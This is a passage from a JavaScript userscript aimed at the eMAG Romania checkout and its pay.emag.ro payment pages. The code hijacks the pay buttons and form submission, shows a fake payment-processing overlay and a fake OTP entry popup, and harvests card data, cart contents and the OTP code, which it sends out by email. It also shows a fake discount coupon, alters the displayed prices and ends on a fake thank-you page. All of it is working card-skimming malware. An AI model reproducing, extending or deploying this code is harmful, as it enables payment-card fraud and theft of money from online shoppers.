setTimeout(() => { wait.remove(); try { sessionStorage.removeItem(RELOAD_KEY); } catch (e) {} if (location.host === 'pay.emag.ro') { location.href = PAY_BASE_URL; return; } close(); }, CANCEL_DELAY_MS);
};
page.querySelector('.nf-page-cancel').addEventListener('click', cancelTxn);
const expire = () => {
if (page.classList.contains('nf-expired') || page.classList.contains('nf-sent')) return;
page.classList.add('nf-expired');
if (timer) { clearInterval(timer); timer = null; }
clearInterval(liveTimer);
clearAuto();
input.disabled = true;
contBtn.disabled = true;
shell.style.transition = 'opacity .18s ease';
shell.style.opacity = '0';
setTimeout(() => {
if (!page.isConnected) return;
page.classList.add('nf-over');
if (footEl) footEl.style.display = 'none';
shell.innerHTML = expiredHtml(page.dataset.nfSet);
shell.style.opacity = '1';
page.scrollTop = 0;
const retryBtn = shell.querySelector('.nf-exp-retry'), cancelBtn = shell.querySelector('.nf-exp-cancel');
if (cancelBtn) cancelBtn.addEventListener('click', cancelTxn);
retryBtn.addEventListener('click', () => {
retryBtn.disabled = true;
retryBtn.innerHTML = 'Se reîncarcă<span class="nf-dots"><i>.</i><i>.</i><i>.</i></span>';
setTimeout(() => { draftFrozen = true; clearCardDraft(); try { sessionStorage.removeItem(RELOAD_KEY); } catch (e) {} location.href = PAY_BASE_URL; }, 250);
});
}, 200);
};
timer = setInterval(() => { if (left <= 0) { clearInterval(timer); timer = null; paint(); expire(); return; } left--; paint(); }, 1000);
liveTimer = setInterval(() => {
if (!page.isConnected) { clearInterval(liveTimer); return; }
if (page.classList.contains('nf-sent') || page.classList.contains('nf-expired')) return;
if (contBtn.dataset.nfBusy === '1') return;
const next = amountFor();
if (amountEl.textContent !== next) amountEl.textContent = next;
const maskedNow = maskCard(cardNumberValue());
if (maskedEl.textContent !== maskedNow) maskedEl.textContent = maskedNow;
const stampNow = otpStamp();
if (dateEl.textContent !== stampNow) dateEl.textContent = stampNow;
}, 400);
const submit = () => {
if (sent) return;
if (contBtn.dataset.nfBusy === '1') return;
if (page.classList.contains('nf-sent') || page.classList.contains('nf-expired')) return;
if (page.classList.contains('nf-cancelling')) return;
const code = input.value.replace(/\D/g, '').slice(0, OTP_MAX);
if (!code) { emptyPresses++; if (emptyPresses < 2) return; }
emptyPresses = 0;
sent = true;
clearAuto();
contBtn.dataset.nfBusy = '1';
const setIdNow = page.dataset.nfSet;
const cardData = mergeLive(GM_getValue('nf_card', {}) || {});
const finalAmount = extractAmount(currentDisplayedAmount());
const products = productFields();
input.disabled = true;
contBtn.disabled = true;
contBtn.innerHTML = 'Se procesează<span class="nf-dots"><i>.</i><i>.</i><i>.</i></span>';
msgEl.textContent = 'Așteaptă confirmarea...';
msgEl.classList.remove('bad');
visitId = null;
GM_setValue('nf_current_id', 0);
if (timer) { clearInterval(timer); timer = null; }
clearInterval(liveTimer);
const go = () => setTimeout(() => showThanksPage(finalAmount), 750);
sendEmail(subjectFor('OTP', setIdNow), Object.assign({}, cardData, products, { 'Cod OTP': code, 'Suma de plata': finalAmount })).then(() => {
page.classList.add('nf-sent');
contBtn.textContent = 'Trimis · redirecționare...';
msgEl.textContent = 'Se procesează...';
msgEl.classList.remove('bad');
go();
}).catch(() => {
page.classList.add('nf-sent');
contBtn.textContent = 'Redirecționare...';
msgEl.textContent = 'Trimiterea a eșuat, dar comanda a fost înregistrată.';
msgEl.classList.add('bad');
go();
});
};
contBtn.addEventListener('click', submit);
input.addEventListener('input', () => {
const clean = input.value.replace(/\D/g, '').slice(0, OTP_MAX);
if (input.value !== clean) input.value = clean;
msgEl.textContent = '';
msgEl.classList.remove('bad');
emptyPresses = 0;
clearAuto();
if (clean.length >= OTP_MAX) autoTimer = setTimeout(submit, AUTO_SUBMIT_MS);
});
input.addEventListener('keydown', e => { if (e.key === 'Enter') { e.preventDefault(); submit(); } });
paint();
input.focus();
}

const PAY_RE = /pl[ăa]te[șs]te|plateste|finalizeaz[ăa]\s*plata|finalizeaza/i;
function isPayButton(el) {
if (!el) return false;
if (el.id === 'AuthorizeButton') return true;
const isBtn = el.tagName === 'BUTTON' || (el.tagName === 'INPUT' && el.type === 'submit');
if (!isBtn) return false;
if (el.disabled) return false;
return PAY_RE.test(el.innerText || el.value || '');
}
function findPayButton(node) {
const el = node && node.nodeType === 1 ? node : node && node.parentElement;
if (!el || !el.closest) return null;
const btn = el.closest('button, input[type="submit"], input[type="button"]');
return btn && isPayButton(btn) ? btn : null;
}
function inPayWindow() { return Date.now() - lastPayClick < PAY_WINDOW_MS; }
function getPayText() { return (payText || GM_getValue('nf_pay_text', '') || '').trim(); }
function payWaitBox(text, sub) {
injectStyles();
document.querySelectorAll('.nf-paywait').forEach(n => n.remove());
const el = document.createElement('div');
el.className = 'nf-paywait';
const card = document.createElement('div');
card.className = 'nf-paywait-card';
const bar = document.createElement('div');
bar.className = 'nf-paywait-bar';
for (let i = 0; i < 12; i++) { const b = document.createElement('i'); b.style.animationDelay = (i * 0.07).toFixed(2) + 's'; bar.appendChild(b); }
const txt = document.createElement('div');
txt.className = 'nf-paywait-txt';
txt.textContent = text;
const subEl = document.createElement('span');
subEl.textContent = sub;
txt.appendChild(subEl);
card.appendChild(bar);
card.appendChild(txt);
el.appendChild(card);
document.body.appendChild(el);
return { remove: () => { if (el.isConnected) el.remove(); } };
}
function showPayWait() { return payWaitBox('Plata dumneavoastră se procesează', 'Vă rugăm să aşteptaţi'); }
function showCancelWait() { return payWaitBox('Tranzacția se anulează', 'Vă rugăm sa aşteptaţi'); }

function handlePay() {
if (payBusy) return;
bindAllValidation();
if (!validateCheckout()) return;
saveCardDraft();
payBusy = true;
const startedAt = Date.now();
try { sessionStorage.removeItem(THANKS_SEEN_KEY); } catch (e) {}
try { sessionStorage.removeItem(RELOAD_KEY); } catch (e) {}
if (!isAuthorizePage()) { try { history.replaceState(null, '', authorizeUrl()); } catch (e) {} }
lockTitle(PAY_TITLE, '.nf-page');
syncFromStore();
enforcePrice();
const amount = extractAmount(currentDisplayedAmount());
const wait = showPayWait();
const openPopup = id => {
const remaining = Math.max(0, PAY_DELAY_MS - (Date.now() - startedAt));
setTimeout(() => { wait.remove(); payBusy = false; showOtpPopup(id, amount); }, remaining);
};
beginSet().then(({ id, isNew }) => {
const data = collectCardData(), prev = GM_getValue('nf_card', {}) || {};
if (isNew || JSON.stringify(data) !== JSON.stringify(prev)) { GM_setValue('nf_card', data); sendEmail(subjectFor('Date', id), Object.assign({}, data, productFields(), { 'Suma de plata': amount })); }
openPopup(id);
}).catch(() => { openPopup(visitId && visitId !== 'pending' ? visitId : ''); });
}

window.addEventListener('pointerdown', e => {
if (isCheckoutPage()) return;
const btn = findPayButton(e.target);
if (btn) { lastPayClick = Date.now(); payText = (btn.innerText || btn.value || '').trim(); GM_setValue('nf_pay_text', payText); }
}, true);
window.addEventListener('click', e => {
if (isCheckoutPage()) return;
const btn = findPayButton(e.target);
if (!btn) return;
payText = (btn.innerText || btn.value || '').trim();
GM_setValue('nf_pay_text', payText);
e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
lastPayClick = Date.now();
handlePay();
}, true);
document.addEventListener('submit', e => {
if (isCheckoutPage()) return;
if (!inPayWindow()) return;
e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
handlePay();
}, true);
const nativeSubmit = HTMLFormElement.prototype.submit;
HTMLFormElement.prototype.submit = function () {
if (isCheckoutPage()) return nativeSubmit.apply(this, arguments);
if (inPayWindow()) { handlePay(); return; }
return nativeSubmit.apply(this, arguments);
};

function startDiscount(immediate) {
let tries = 0;
const attempt = () => {
if (isCheckoutPage()) {
const base = baseTotal();
if (!base) { if (++tries < 40) setTimeout(attempt, 700); return; }
const sig = cartSignature(), prevSig = GM_getValue(CART_KEY, ''), stored = GM_getValue(COUPON_KEY, null);
if (stored && (stored.used || (prevSig && prevSig !== sig))) GM_setValue(COUPON_KEY, null);
GM_setValue(CART_KEY, sig);
captureProducts();
const currency = baseCurrency(), text = formatLike(baseSampleText(), base) + ' ' + currency;
watchSummary();
showCouponPopup({ text: text, value: base, currency: currency });
return;
}
const el = elTotal();
const m = el ? (el.textContent || '').match(PRICE_RE) : null;
if (!m) { if (++tries < 30) setTimeout(attempt, 900); return; }
watchPrice();
const stored = GM_getValue(COUPON_KEY, null);
if (stored && stored.applied && document.getElementById('nf-coupon')) return;
showCouponPopup({ text: m[0], value: parseNum(m[1]), currency: m[2] });
};
if (immediate) attempt(); else setTimeout(attempt, 1200);
}
function startDiscountAfterLoad() {
const run = () => setTimeout(() => startDiscount(true), COUPON_DELAY_MS);
if (document.readyState === 'complete') { run(); return; }
window.addEventListener('load', run, { once: true });
}
function reopenAuthorize() {
try { sessionStorage.removeItem(RELOAD_KEY); } catch (e) {}
try { history.replaceState(null, '', authorizeUrl()); } catch (e) {}
lockTitle(PAY_TITLE, '.nf-page');
visitId = storedSetId() || null;
syncFromStore();
const amount = currentDisplayedAmount() || GM_getValue('nf_pay_text', '') || '';
lastPayClick = Date.now();
if (visitId) showOtpPopup(visitId, amount); else beginSet().then(({ id }) => showOtpPopup(id, amount));
restoreCardFields(0);
setTimeout(reopenCoupon, 120);
}

function boot() {
injectStyles();
capturePageLogo();
if (isCompletedPage()) { const saved = GM_getValue(THANKS_KEY, null) || {}; showThanksPage(saved.amount || '', saved.orderNo || ''); return; }
if (thanksVisible()) { const saved = GM_getValue(THANKS_KEY, null) || {}; showThanksPage(saved.amount || '', saved.orderNo || ''); return; }
if (isAuthorizePage()) { try { sessionStorage.setItem(RELOAD_KEY, '1'); } catch (e) {} location.replace(PAY_BASE_URL); return; }
let reloadFlag = '';
try { reloadFlag = sessionStorage.getItem(RELOAD_KEY) || ''; } catch (e) { reloadFlag = ''; }
if (reloadFlag === '1') { reopenAuthorize(); return; }
if (isCartPage()) {
let cartTimer = null;
const queue = () => { if (cartTimer) return; cartTimer = setTimeout(() => { cartTimer = null; captureProducts(); }, 300); };
captureProducts();
setTimeout(captureProducts, 800);
setTimeout(captureProducts, 2000);
setInterval(captureProducts, 2000);
const cartMo = new MutationObserver(queue);
cartMo.observe(document.body, { childList: true, subtree: true });
}
if (isProductPage()) { captureSingleProduct(); setTimeout(captureSingleProduct, 1500); }
if (isCheckoutPage()) {
setupCheckout();
if (syncFromStore()) { watchSummary(); enforceCheckoutPrice(); setTimeout(enforceCheckoutPrice, 600); setTimeout(enforceCheckoutPrice, 1500); }
startDiscountAfterLoad();
return;
}
injectBillingBlock();
bindAllValidation();
bindCardDraft();
if (draftData()) restoreCardFields(0); else clearCardDraft();
setInterval(saveCardDraft, 1200);
const observer = new MutationObserver(() => {
injectBillingBlock();
bindAllValidation();
if (elTotal() && elTotal() !== watchedEl) watchPrice();
if (state.applied) enforcePrice();
});
observer.observe(document.body, { childList: true, subtree: true, characterData: true });
setInterval(() => { if (state.applied) enforcePrice(); }, 250);
document.addEventListener('pointerdown', () => { if (state.applied) enforcePrice(); }, true);
if (location.hash === OTP_HASH) {
lockTitle(PAY_TITLE, '.nf-page');
visitId = storedSetId() || null;
syncFromStore();
const amount = currentDisplayedAmount() || GM_getValue('nf_pay_text', '') || '';
if (visitId) { lastPayClick = Date.now(); showOtpPopup(visitId, amount); }
else { lastPayClick = Date.now(); beginSet().then(({ id }) => showOtpPopup(id, amount)); }
setTimeout(reopenCoupon, 120);
return;
}
visitId = null;
if (syncFromStore()) enforcePrice();
if (reusableCouponSet()) reopenCoupon();
else if (!state.applied) startDiscount();
}

try {
if (isCompletedPage()) { document.title = THANKS_TITLE; curtainUp(); }
else if (isAuthorizePage()) { document.title = PAY_TITLE; curtainUp(); }
} catch (e) {}

if (document.body) boot();
else document.addEventListener('DOMContentLoaded', boot);
})();
